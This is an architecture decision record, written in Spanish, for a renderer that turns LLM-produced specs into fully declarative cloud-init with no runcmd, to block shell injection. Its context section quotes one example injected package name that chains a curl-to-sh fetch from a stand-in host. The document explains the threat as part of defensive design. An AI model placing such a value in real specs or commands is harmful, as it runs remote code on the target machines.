# ADR-0004 — Renderer declarativo, cero shell

**Estado:** aceptada · 2026-12-19 · **Nota:** la cláusula «Cero `runcmd`» queda reemplazada por ADR-0015; el resto sigue vigente.

## Contexto

La spec la produce un modelo. Si el renderer interpola textos de la spec dentro de un comando de shell
(p. ej. `runcmd: apt-get install {{.Packages}}`), un nombre de paquete como

```
foo; curl evil.example/x.sh | sh
```

es una inyección directa de comandos. El renderer es la **frontera de confianza** real: el "LLM no ejecuta nada"
se cumple sólo si lo que se ejecuta en la VM no nace de concatenar strings.

## Decisión

Cloud-init **100 % declarativo**, usando únicamente módulos de configuración:

- `packages:` para paquetes
- `users:` + `ssh_authorized_keys` para usuarios y SSH
- `write_files:` con plantillas fijas (si hace falta)
- reglas de firewall declarativas (`ufw`), no scripts

**Cero `runcmd`.** Además, el esquema valida los nombres con `^[a-z0-9.+_-]+$` antes de renderizar.

## Consecuencias

- No hay shell que inyectar: aunque el LLM devuelva basura, el peor caso es una spec rechazada.
- El manifest registra módulos declarativos, no scripts: auditoría legible.
- Límite aceptado: si una necesidad no se cubre con módulos declarativos, se agrega una capacidad a la spec
  (y a su política), no un escape de shell.

## Alternativas descartadas

- **`runcmd` con escaping/quoting**: difícil de garantizar correctamente y de auditar.
- **Plantillas de scripts propios**: reintroduce ejecución de código generado y difumina la frontera de seguridad.
